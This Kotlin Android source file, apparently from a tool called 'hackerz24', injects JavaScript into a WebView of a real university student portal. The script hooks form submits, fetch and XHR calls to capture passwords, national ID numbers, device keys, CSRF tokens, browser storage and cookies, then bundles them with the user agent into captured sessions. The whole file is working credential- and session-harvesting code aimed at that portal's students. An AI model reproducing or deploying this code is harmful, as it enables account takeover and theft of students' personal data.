package com.example.hackerz24.capture

import android.webkit.CookieManager
import android.webkit.WebView
import com.example.hackerz24.core.LogBus
import com.example.hackerz24.model.CapturedSession
import com.example.hackerz24.model.Cookie
import org.json.JSONObject
import org.json.JSONTokener

/**
 * Automatic capture from the app's own WebView: on page load, on form submit,
 * on fetch/XHR and on every important value found in localStorage.
 * There is no clipboard reading anywhere in this app.
 */
object WebViewCapture {

    private const val BASE = "https://student.metmans.edu.eg"

    private const val READ_JS = """
        (function(){
          function q(n){
            var e=document.querySelector('[name="'+n+'"]');
            return e?String(e.value||''):'';
          }
          var o={};
          ['mdk','device_key','met_device_key','device_id','device_type','os_version',
           'num_id','password','_token','csrf_token'].forEach(function(k){o[k]=q(k);});
          try{
            ['mdk','device_key','met_device_key','device_id','num_id'].forEach(function(k){
              o['ls_'+k]=localStorage.getItem(k)||'';
              o['ss_'+k]=sessionStorage.getItem(k)||'';
            });
          }catch(e){}
          o.__cookie=document.cookie||'';
          o.user_agent=navigator.userAgent;
          o.url=location.href;
          return JSON.stringify(o);
        })();
    """

    /**
     * Hooks the page once. HZ24Bridge.deliver(json, url) is implemented by the
     * WebView owner; the hook stays harmless if the bridge is missing.
     */
    private val HOOK_JS = """
        (function(){
          if(window.__hz24_hooked){return;}
          window.__hz24_hooked=true;
          function collect(){
            var o={};
            try{
              document.querySelectorAll('input[name],textarea[name],select[name]').forEach(function(el){
                if(el && el.name && el.value){o[el.name]=String(el.value);}
              });
            }catch(e){}
            try{
              ['mdk','device_key','met_device_key','device_id','num_id'].forEach(function(k){
                var v=localStorage.getItem(k)||sessionStorage.getItem(k);
                if(v){o['ls_'+k]=v;}
              });
            }catch(e){}
            o.__cookie=document.cookie||'';
            o.__url=location.href;
            return o;
          }
          function send(extra){
            try{
              var o=collect();
              if(extra){for(var k in extra){o[k]=extra[k];}}
              if(window.HZ24Bridge&&window.HZ24Bridge.deliver){
                window.HZ24Bridge.deliver(JSON.stringify(o), location.href);
              }
            }catch(e){}
          }
          window.__hz24_send=send;
          var lastNet=0;
          function netSend(o){
            try{
              var now=Date.now();
              if(now-lastNet<700){return;}
              lastNet=now;
              send(o);
            }catch(e){}
          }
          try{send();}catch(e){}
          document.addEventListener('submit',function(e){
            var o={};
            try{
              new FormData(e.target).forEach(function(v,k){ if(typeof v==='string'){o[k]=v;} });
            }catch(err){}
            send(o);
          },true);
          try{
            var nativeFetch=window.fetch;
            if(nativeFetch){
              window.fetch=function(){
                try{
                  var args=arguments;
                  var body=args[1]&&args[1].body;
                  var o={};
                  if(typeof body==='string'){ o.__body=body; }
                  netSend(o);
                }catch(e){}
                return nativeFetch.apply(this,arguments);
              };
            }
          }catch(e){}
          try{
            var nativeOpen=XMLHttpRequest.prototype.open;
            var nativeSend=XMLHttpRequest.prototype.send;
            XMLHttpRequest.prototype.open=function(method,url){
              try{this.__hz24_url=url;}catch(e){}
              return nativeOpen.apply(this,arguments);
            };
            XMLHttpRequest.prototype.send=function(body){
              try{
                var o={__request:this.__hz24_url||''};
                if(typeof body==='string'){o.__body=body;}
                netSend(o);
              }catch(e){}
              return nativeSend.apply(this,arguments);
            };
          }catch(e){}
        })();
    """.trimIndent()

    fun capture(webView: WebView, site: String, onResult: (CapturedSession) -> Unit) {
        val cookies = currentCookies()
        webView.evaluateJavascript(READ_JS) { raw ->
            val fields = parseFields(raw)
            val userAgent = fields.remove("user_agent").orEmpty()
                .ifBlank { webView.settings.userAgentString.orEmpty() }
            val pageUrl = fields.remove("url").orEmpty().ifBlank { webView.url.orEmpty() }
            val cookieHeader = fields.remove("__cookie").orEmpty()
            val allCookies = CaptureParser.mergeCookies(cookies, cookiesFromDocument(site, cookieHeader))
            onResult(
                CaptureParser.buildSession(
                    site = site,
                    url = pageUrl,
                    fields = fields,
                    cookies = allCookies,
                    userAgent = userAgent,
                    source = "webview"
                )
            )
        }
    }

    /** Called from the JavaScript bridge on form submit / fetch / XHR. */
    fun captureFromBridge(
        webView: WebView,
        site: String,
        json: String,
        url: String,
        onResult: (CapturedSession) -> Unit
    ) {
        val fields = linkedMapOf<String, String>()
        val obj = runCatching { JSONObject(json) }.getOrNull() ?: return
        obj.keys().forEach { key ->
            val value = obj.optString(key)
            if (value.isNotBlank()) fields[key] = value
        }
        val cookieHeader = fields.remove("__cookie").orEmpty()
        fields.remove("__url")
        val request = fields.remove("__request").orEmpty()
        val body = fields.remove("__body").orEmpty()
        if (body.isNotBlank()) {
            if (body.trimStart().startsWith("{")) fields.putAll(CaptureParser.parseJson(body))
            else fields.putAll(CaptureParser.parseForm(body))
        }
        val finalUrl = url.ifBlank {
            if (request.startsWith("http")) request else webView.url.orEmpty()
        }
        val cookies = CaptureParser.mergeCookies(
            currentCookies(),
            cookiesFromDocument(site, cookieHeader)
        )
        onResult(
            CaptureParser.buildSession(
                site = site,
                url = finalUrl,
                fields = fields,
                cookies = cookies,
                userAgent = webView.settings.userAgentString.orEmpty(),
                source = "webview-form"
            )
        )
    }

    fun installHooks(webView: WebView) {
        webView.evaluateJavascript(HOOK_JS) { }
    }

    fun currentCookies(): List<Cookie> {
        // No flush() here: getCookie already returns the in-memory value and
        // flushing on every fetch/XHR caused unnecessary disk I/O (slowness).
        val manager = CookieManager.getInstance()
        val merged = linkedMapOf<String, Cookie>()
        listOf(BASE, "https://metmans.edu.eg", "https://student.metmans.edu.eg").forEach { url ->
            CaptureParser.cookiesFromHeader(manager.getCookie(url).orEmpty()).forEach {
                merged["${it.name}@${it.domain}"] = it
            }
        }
        return merged.values.toList()
    }

    private fun cookiesFromDocument(site: String, header: String): List<Cookie> =
        CaptureParser.cookiesFromHeader(header).map {
            if (it.domain.isBlank()) it.copy(domain = site) else it
        }

    private fun parseFields(raw: String?): LinkedHashMap<String, String> {
        val out = linkedMapOf<String, String>()
        val json = decodeJsString(raw)
        val obj = runCatching { JSONObject(json) }.getOrNull() ?: return out
        obj.keys().forEach { key ->
            val value = obj.optString(key)
            if (value.isNotBlank()) out[key] = value
        }
        return out
    }

    /** evaluateJavascript returns a JSON string literal containing our JSON string. */
    private fun decodeJsString(raw: String?): String {
        if (raw.isNullOrBlank() || raw == "null") return "{}"
        return runCatching {
            when (val value = JSONTokener(raw).nextValue()) {
                is String -> value
                is JSONObject -> value.toString()
                else -> "{}"
            }
        }.getOrDefault("{}")
    }

    fun logFailure(tag: String, throwable: Throwable) {
        LogBus.add(tag, throwable.javaClass.simpleName + ": " + throwable.message)
    }
}
